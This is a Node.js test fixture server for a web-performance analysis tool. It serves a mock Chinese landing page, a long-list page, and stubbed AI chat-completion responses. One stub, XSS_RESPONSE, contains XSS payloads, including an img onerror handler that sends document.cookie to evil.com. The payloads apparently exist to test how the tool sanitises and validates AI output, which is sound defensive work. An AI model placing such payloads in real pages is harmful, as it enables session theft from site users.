/**
 * Deterministic fixture server — serves a predictable H5 page and AI API stubs.
 * Usage: node tests/fixtures/server.js
 * Listens on 127.0.0.1:4173
 */
const http = require('node:http');

const PORT = 4173;
const HOST = '127.0.0.1';

// Build a deep-nested DOM (33 levels) with 1601 total nodes
// Build a realistic H5 landing page with controlled performance characteristics.
// Triggers: deep-dom (33 levels), large-dom (1601+ nodes), image-dimensions, long-tasks.
function buildFixtureHTML() {
  // Deep nested component tree (simulates component framework nesting)
  let deep = '';
  for (let i = 0; i < 33; i++) {
    deep += `<div class="card-stack-${i}" style="padding:1px">`;
  }
  // Bulk nodes (simulates large product grid)
  for (let i = 0; i < 50; i++) {
    deep += `<span class="product-chip chip-${i}"><span class="chip-icon"></span><span class="chip-label">标签${i}</span><span class="chip-badge"></span><span class="chip-dot"></span><span class="chip-arrow"></span></span>`;
  }
  for (let i = 0; i < 32; i++) {
    deep += `</div>`;
  }

  return `<!DOCTYPE html>
<html lang="zh-CN">
<head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>Fixture Page - 移动端落地页</title>
<link rel="stylesheet" href="/assets/fixture.css">
<style>
  *,*::before,*::after{box-sizing:border-box;margin:0;padding:0}
  body{font-family:-apple-system,BlinkMacSystemFont,"PingFang SC","Microsoft YaHei",sans-serif;color:#1a1a2e;background:#f5f5f7;line-height:1.6}
  .hero{position:relative;height:320px;background:linear-gradient(135deg,#6366f1 0%,#8b5cf6 40%,#ec4899 100%);overflow:hidden}
  .hero::after{content:'';position:absolute;top:-50%;right:-20%;width:300px;height:300px;background:rgba(255,255,255,.08);border-radius:50%}
  .hero-content{position:relative;z-index:1;padding:48px 24px 0;color:#fff}
  .hero-content h1{font-size:28px;font-weight:800;margin-bottom:8px;text-shadow:0 2px 8px rgba(0,0,0,.15)}
  .hero-content p{font-size:15px;opacity:.85;margin-bottom:24px}
  .cta-btn{display:inline-block;padding:12px 32px;background:#fff;color:#6366f1;border-radius:24px;font-weight:700;font-size:15px;text-decoration:none;box-shadow:0 4px 16px rgba(0,0,0,.12)}
  .section{padding:24px 20px}
  .section h2{font-size:18px;font-weight:700;margin-bottom:12px;color:#1a1a2e}
  .card-grid{display:grid;grid-template-columns:repeat(2,1fr);gap:12px}
  .product-card{background:#fff;border-radius:12px;padding:16px;box-shadow:0 2px 8px rgba(0,0,0,.06)}
  .product-card .thumb{width:100%;height:120px;background:#eef2ff;border-radius:8px;margin-bottom:10px;display:flex;align-items:center;justify-content:center;color:#6366f1;font-size:32px}
  .product-card .name{font-size:14px;font-weight:600;margin-bottom:4px}
  .product-card .price{font-size:16px;font-weight:800;color:#6366f1}
  .product-card .meta{font-size:11px;color:#9ca3af;margin-top:4px}
  .footer{text-align:center;padding:32px 20px;font-size:12px;color:#9ca3af}
</style>
</head>
<body>
  <div class="hero">
    <div class="hero-content">
      <h1>Fixture Page 性能测试</h1>
      <p>模拟典型移动端 H5 落地页：渐变 Hero、产品卡片、深层组件嵌套、长任务脚本</p>
      <a class="cta-btn" href="#products">立即体验</a>
    </div>
  </div>
  <div id="app">
    <div class="section">
      <h2>推荐产品</h2>
      <div class="card-grid" id="products">
        <div class="product-card"><div class="thumb">📱</div><div class="name">智能手机 Pro</div><div class="price">¥4,999</div><div class="meta">已售 2.3 万件</div></div>
        <div class="product-card"><div class="thumb">💻</div><div class="name">轻薄笔记本</div><div class="price">¥6,299</div><div class="meta">已售 1.8 万件</div></div>
        <div class="product-card"><div class="thumb">⌚</div><div class="name">智能手表 S3</div><div class="price">¥1,299</div><div class="meta">新品上市</div></div>
        <div class="product-card"><div class="thumb">🎧</div><div class="name">降噪耳机</div><div class="price">¥899</div><div class="meta">热销爆款</div></div>
      </div>
    </div>
    <div class="section">
      <h2>品牌合作</h2>
      <img src="/assets/fixture.svg" alt="合作品牌标识" style="width:100%;max-width:400px;display:block;margin:0 auto">
      <p style="text-align:center;font-size:13px;color:#6b7280;margin-top:8px">以上品牌已通过性能认证</p>
    </div>
    <div class="section">
      <h2>深入探索</h2>
      ${deep}
    </div>
  </div>
  <div class="footer">© 2026 PerfAgent Fixture · 仅供性能测试使用</div>
  <script src="/assets/fixture.js"></` + `script>
  <script>
    // Simulate a >350ms third-party analytics initialization
    var _analyticsStart = performance.now();
    while (performance.now() - _analyticsStart < 360) { /* blocking init */ }
  </` + `script>
</body>
</html>`;
}


// Build long-list incremental loading fixture
function buildLongListFixtureHTML() {
  // Initial 20 items
  let items = '';
  for (let id = 1; id <= 20; id++) {
    items += `<div class="fixture-item" data-item-id="${id}" style="height:72px;line-height:72px;border-bottom:1px solid #eee;padding:0 16px;">列表项 ${id}</div>`;
  }

  return `<!DOCTYPE html>
<html lang="zh-CN">
<head><meta charset="UTF-8"><title>长列表滚动测试</title>
<style>
  body { margin: 0; font-family: sans-serif; }
  .fixture-item { box-sizing: border-box; }
</style>
</head>
<body>
  <h1 style="padding:16px;margin:0;">长列表增量加载测试</h1>
  <div id="fixture-list" data-page="1" data-total="100">
    ${items}
  </div>
  <div id="fixture-sentinel" style="height:1px;"></div>
  <script>
    (function() {
      var list = document.getElementById('fixture-list');
      var loading = false;
      var currentPage = 1;

      window.addEventListener('scroll', function() {
        if (loading) return;
        if (currentPage >= 5) return; // Stop after 5 pages

        var scrollBottom = window.scrollY + window.innerHeight;
        var docBottom = document.documentElement.scrollHeight;

        if (docBottom - scrollBottom <= 160) {
          loading = true;
          // Simulate 80ms synchronous work
          var start = performance.now();
          while (performance.now() - start < 80) { /* block */ }

          currentPage++;
          var startId = (currentPage - 1) * 20 + 1;
          var endId = Math.min(currentPage * 20, 100);
          var fragment = document.createDocumentFragment();
          for (var id = startId; id <= endId; id++) {
            var div = document.createElement('div');
            div.className = 'fixture-item';
            div.setAttribute('data-item-id', String(id));
            div.style.cssText = 'height:72px;line-height:72px;border-bottom:1px solid #eee;padding:0 16px;';
            div.textContent = '\\u5217\\u8868\\u9879 ' + id;
            fragment.appendChild(div);
          }
          list.appendChild(fragment);
          list.setAttribute('data-page', String(currentPage));
          loading = false;
        }
      });

      // Generate a moderate long task on load
      var ltStart = performance.now();
      while (performance.now() - ltStart < 180) { /* block */ }
    })();
  <\\/script>
</body>
</html>`;
}
// Valid AI response (Chinese)
const SUCCESS_RESPONSE = JSON.stringify({
  choices: [{
    message: {
      content: JSON.stringify({
        keyIssues: [
          {
            title: "检测到额外的渲染阻塞资源",
            severity: "high",
            metric: "FCP",
            detail: "页面头部同步加载了第三方分析脚本，延迟首屏绘制约 200ms。"
          }
        ],
        optimizations: [
          {
            title: "延迟加载分析脚本",
            priority: "high",
            category: "loading",
            effort: "low",
            impact: "high",
            detail: "将分析脚本改用 async 或 defer 属性加载，解除渲染阻塞。",
            actionItems: ["为 script 标签添加 async 属性", "验证分析事件仍能正常触发"]
          }
        ]
      })
    }
  }]
});

const XSS_RESPONSE = JSON.stringify({
  choices: [{
    message: {
      content: JSON.stringify({
        keyIssues: [
          {
            title: "x\"><img src=x onerror=alert(1)>",
            severity: "xss_attack",
            metric: "<script>alert(1)</script>",
            detail: "<img src=x onerror=fetch('https://evil.com/steal?'+document.cookie)>"
          },
          {
            title: "看似正常但严重性无效",
            severity: "CRITICAL",
            metric: "LCP",
            detail: "此严重性为大写，应被拒绝"
          }
        ],
        optimizations: [
          {
            title: "<div onclick='alert(1)'>click</div>",
            priority: "INVALID",
            category: "exploit",
            effort: "extreme",
            impact: "nuclear",
            detail: "a".repeat(700),
            actionItems: ["<script>alert(1)</script>", "a".repeat(300), "ok item"]
          }
        ]
      })
    }
  }]
});

const server = http.createServer((req, res) => {
  const url = new URL(req.url, `http://${HOST}:${PORT}`);

  // CORS headers for all responses
  res.setHeader('Access-Control-Allow-Origin', '*');
  res.setHeader('Access-Control-Allow-Methods', 'GET, POST, OPTIONS');
  res.setHeader('Access-Control-Allow-Headers', 'Content-Type, Authorization');

  if (req.method === 'OPTIONS') {
    res.writeHead(204);
    res.end();
    return;
  }

  // GET /fixture
  if (req.method === 'GET' && url.pathname === '/fixture') {
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
    res.end(buildFixtureHTML());
    return;
  }

  // GET /fixture/long-list
  if (req.method === 'GET' && url.pathname === '/fixture/long-list') {
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
    res.end(buildLongListFixtureHTML());
    return;
  }

  // GET /api/items?page=N&size=20
  if (req.method === 'GET' && url.pathname === '/api/items') {
    const page = Math.max(1, parseInt(url.searchParams.get('page')) || 1);
    const size = Math.max(1, Math.min(100, parseInt(url.searchParams.get('size')) || 20));
    const total = 100;
    const start = (page - 1) * size;
    const items = [];
    if (start < total) {
      const end = Math.min(start + size, total);
      for (let i = start; i < end; i++) {
        items.push({ id: i + 1, label: `列表项 ${i + 1}` });
      }
    }
    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ page, size, total, items }));
    return;
  }

  // POST /v1/chat/completions
  if (req.method === 'POST' && url.pathname === '/v1/chat/completions') {
    const auth = req.headers.authorization || '';

    if (auth === 'Bearer success') {
      res.writeHead(200, { 'Content-Type': 'application/json' });
      res.end(SUCCESS_RESPONSE);
      return;
    }

    if (auth === 'Bearer xss') {
      res.writeHead(200, { 'Content-Type': 'application/json' });
      res.end(XSS_RESPONSE);
      return;
    }

    // Any other token → 500
    res.writeHead(500, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ error: { message: 'Internal server error' } }));
    return;
  }

  // GET /assets/fixture.css — realistic external stylesheet
  if (req.method === 'GET' && url.pathname === '/assets/fixture.css') {
    res.writeHead(200, { 'Content-Type': 'text/css; charset=utf-8' });
    res.end([
      '.hero { background: linear-gradient(135deg, #667eea, #764ba2); }',
      '.hero-overlay { position: absolute; inset: 0; background: rgba(0,0,0,.08); }',
      '.nav-bar { display: flex; align-items: center; padding: 12px 16px; gap: 12px; }',
      '.nav-logo { width: 32px; height: 32px; border-radius: 8px; background: rgba(255,255,255,.2); }',
      '.nav-title { font-size: 16px; font-weight: 600; color: #fff; }',
      '.search-bar { margin: 0 16px; padding: 10px 14px; background: rgba(255,255,255,.15); border-radius: 20px; }',
      '.search-bar input { background: none; border: none; color: #fff; font-size: 14px; width: 100%; outline: none; }',
      '.banner-carousel { display: flex; gap: 12px; padding: 12px 16px; overflow-x: auto; scroll-snap-type: x mandatory; }',
      '.banner-slide { flex: 0 0 280px; height: 140px; background: linear-gradient(135deg, #667eea, #8b5cf6); border-radius: 12px; scroll-snap-align: start; }',
      '.tab-bar { display: flex; gap: 0; padding: 0 16px; border-bottom: 1px solid #eee; }',
      '.tab-item { padding: 10px 16px; font-size: 14px; font-weight: 500; color: #6b7280; border-bottom: 2px solid transparent; }',
      '.tab-item.active { color: #6366f1; border-bottom-color: #6366f1; }',
      '.loading-skeleton { height: 16px; background: linear-gradient(90deg, #f0f0f0 25%, #e0e0e0 50%, #f0f0f0 75%); background-size: 200% 100%; animation: shimmer 1.5s infinite; border-radius: 4px; }',
      '@keyframes shimmer { 0% { background-position: 200% 0; } 100% { background-position: -200% 0; } }',
      '.modal-overlay { position: fixed; inset: 0; background: rgba(0,0,0,.5); display: flex; align-items: flex-end; justify-content: center; z-index: 1000; }',
      '.modal-sheet { width: 100%; max-width: 480px; background: #fff; border-radius: 20px 20px 0 0; padding: 24px 20px; }',
    ].join('\n') + '\n');
    return;
  }

  // GET /assets/fixture.js — realistic third-party analytics stub
  if (req.method === 'GET' && url.pathname === '/assets/fixture.js') {
    res.writeHead(200, { 'Content-Type': 'application/javascript; charset=utf-8' });
    res.end([
      'window.fixtureResourceLoaded = true;',
      '(function(){',
      "  var events = [];",
      "  window._fixtureAnalytics = {",
      "    track: function(e,d){ events.push({ event: e, data: d, ts: Date.now() }); },",
      "    getEvents: function(){ return events; },",
      "    getPageInfo: function(){ return { url: location.href, referrer: document.referrer, viewport: { w: innerWidth, h: innerHeight } }; }",
      "  };",
      '  window._fixtureAnalytics.track("page_view", { title: document.title });',
      '})();',
    ].join('\n') + '\n');
    return;
  }

  // GET /assets/fixture.svg — logo-style vector graphic
  if (req.method === 'GET' && url.pathname === '/assets/fixture.svg') {
    res.writeHead(200, { 'Content-Type': 'image/svg+xml; charset=utf-8' });
    res.end('<svg xmlns="http://www.w3.org/2000/svg" width="200" height="60" viewBox="0 0 200 60">'
      + '<rect width="200" height="60" rx="10" fill="#f5f5f7"/>'
      + '<circle cx="30" cy="30" r="18" fill="#6366f1"/>'
      + '<text x="60" y="37" font-family="sans-serif" font-size="20" font-weight="700" fill="#1a1a2e">PerfAgent</text>'
      + '</svg>\n');
    return;
  }

  // 404
  res.writeHead(404, { 'Content-Type': 'text/plain' });
  res.end('Not Found');
});

// Export for unit testing
module.exports = { buildFixtureHTML, buildLongListFixtureHTML, SUCCESS_RESPONSE, XSS_RESPONSE, createServer: () => server };

// Only start listening when run directly
if (require.main === module) {
  server.listen(PORT, HOST, () => {
    process.stdout.write(`fixture ready http://${HOST}:${PORT}/fixture\n`);
  });
}
